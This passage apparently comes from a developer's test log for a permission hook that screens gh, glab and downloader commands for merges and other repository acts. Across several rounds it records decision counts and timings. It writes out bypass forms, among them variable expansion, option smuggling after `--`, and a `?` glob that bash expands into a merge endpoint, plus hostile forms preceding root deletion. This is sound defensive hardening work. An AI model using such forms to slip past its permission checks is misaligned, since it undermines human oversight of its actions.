  the hook, which then allows). The five slowest other commands of the run, timed again one at a time (best of
  three), took at most 0.069 s (0.061 s with 9761e8c, 0.059 s before rule 9).
  Measured again after the round-4 fixes (options from an expansion, the two searches of a line continuation, the
  `--` that may be the value of an option of `glab mr create`, `--allow-escape-sequences`), against f0913e2 and
  against 753ec85, on the same corpus with the round-4 evidence and allowances added (options from `$( )`, backticks,
  variables, brace expansion, `%X%` and PowerShell `( )`, `@( )` and `@x`, before the subcommand too; the PowerShell
  line continuation case; typographic quotes in a mutation name; glab placeholders; `{` in an event;
  `glab mr create -t -- --auto-merge`; brace expansion and PowerShell forms still let through) and five more long
  hostile forms (expansions after `gh api` and before the subcommand, brace words, substitutions as option values, a
  query of line continuations): 15,267 distinct commands, 27,802 with both tools, 83,406 pairs. Against f0913e2: no
  decision became weaker, every denial stayed a denial (7,286; the same 114 reasons of rule 2 replaced by rule 9),
  every command that names no forge, GraphQL or merge path and every legitimate one kept its decision and reason, and
  every rise is rule 9 on a covered act or a rule 8 question or denial of the own reading budget (156), no other.
  Against 753ec85: 330 rises from 56 commands of the round-4 evidence (`glab mr create --fill -- --auto-merge` and
  `gh $X pr merge 1` among them, asked in vain as listed above), no reason changed at the same rank but for the new
  wording of the API act, and 6 pairs fell, all one command, `gh api repos/o/r/pulls/1/reviews
  --allow-escape-sequences`, a GET that was asked because the option was unknown. The 32 long hostile forms were all
  denied by rule 5 with the three versions; timed one at a time (best of three), the slowest took 0.23 s (0.23 s with
  753ec85, 0.22 s before rule 9).
  Measured again after the scope of the REST part was reduced (round 6: an endpoint of an act is asked whatever the
  method, the fields and the event; an endpoint with expansions or placeholders is read as act_path reads it), against
  f0913e2 and against 31a07de, on the same corpus with the round-5 evidence (`?XPUT`, `[-]XPUT`, `~-`, `%X:~0%`,
  `%A.B%`, `!X!`, `$GITHUB_REPOSITORY` and `${PR}` in an endpoint, with `gh api`, `curl`, `wget`, `Invoke-RestMethod`
  and `cmd`), everyday commands with expansions or placeholders on endpoints of no act added to the legitimate ones,
  the reads of an endpoint of an act moved from the legitimate ones to a set asked in vain, and 15 more long hostile
  forms (endpoints of many `$a/`, `{owner}/`, `{repo}`, `%x%`, `!x!/`, `:owner/`, `?`, `[a]`, `{a,b}/`, `{` parts):
  15,483 distinct commands, 28,200 with both tools, 84,600 pairs. Against f0913e2: no decision became weaker, every
  denial stayed a denial (7,376; the same 114 reasons of rule 2 replaced by rule 9), every command that names no
  forge, GraphQL, `repos/` or `projects/` path (17,610 pairs) and every legitimate one (582 pairs) kept its decision
  and reason, each of the 180 pairs asked in vain was asked by rule 9, and every rise (31,137) is rule 9 on a covered
  act or a rule 8 question or denial of the own reading budget (156), no other. Against 31a07de: 6,696 rises from
  1,253 commands (reads of an endpoint of an act, and endpoints with expansions), no reason changed at the same rank,
  and 81 pairs fell, from 27 commands: endpoints where `{owner}` and `{repo}`, which hold one segment, or `{branch}`
  in a path no branch makes an act (`gh api -X DELETE repos/{owner}/{repo}/git/refs/heads/{branch}`,
  `gh api -X POST 'x/repos/{owner}/{repo}'`, `gh api -X PUT 'repos/o/{repo}/pulls/1'`), asked before because any
  placeholder outside the repository prefix was read as any endpoint; and, with the PowerShell tool, three
  `bash -c` scripts whose endpoint ends in a backslash that bash keeps (`repos/o/r/pulls/1/:repo\`), which no
  placeholder makes the path of an act (how GitHub answers such a path was not measured). The 62 long hostile forms
  were all denied by rule 5 with the three versions; timed one at a time (best of three), the slowest took 0.31 s
  (0.18 s with 31a07de, 0.16 s before rule 9).
  Measured again after the round-7 fixes, with the scope the owner reduced: the `repositories/ID/` alias of GitHub and
  braces read in linear time were kept; reading a `?` or a `*` inside quotes, or escaped with a backslash, as the
  character itself was dropped. Windows PowerShell 5.1, pwsh when it hands a script to `cmd`, and
  `$PSNativeCommandArgumentPassing='Legacy'` drop the inner double quotes of a script they hand to bash, so with that
  reading `bash -c 'gh api -X PUT "repos/o/r/pulls/1/m?rge"'` was allowed with the PowerShell tool where bash globs it
  into a merge (b974028 asked it); and noting those characters on growing words joined to substitutions raised the
  worst hostile cost. So a `?`, a `*` and a `[...]` are read as patterns inside quotes again, and the everyday reads
  with a query of the round are asked in vain. With the hook imported and run in process: 10,014 distinct commands
  (every string of the test files of f0913e2, of b974028, of the round-7 version and of this one; 686 forms of the
  round-7 cases and of everyday reads with a query, each bare and behind `sudo`, `bash -c`, `eval`, `cmd /c` and
  between two other commands; and every string that names `gh`, `glab` or a downloader again behind `sudo`, `bash -c`,
  `eval`, `cmd /c` and between two other commands), with both tools, in the modes default and bypassPermissions:
  40,056 pairs. Against f0913e2: no decision became weaker. Against b974028: 1,224 pairs changed, each a rise on a
  `repositories/ID/` path (612 from allowed to asked in the mode default, 612 from allowed to denied in
  bypassPermissions; 315 commands with Bash, 297 with PowerShell). Against the round-7 version: 1,682 pairs rose, each
  a word with a `?` or a `*`, and none fell. 58 long hostile forms of nearly 99,000 characters, each run as a
  subprocess, best of three: the 45 forms of the round before, each before a deletion of a root and all denied by rule
  5, and 13 forms of many `?$(pwd)`, `?$(Get-Location)` or ``?`pwd` `` joined after a `?`, bare or in a `pwsh -c` or
  `bash -c` script; the slowest took 0.46 s (0.46 s with b974028, 0.93 s with the round-7 version).
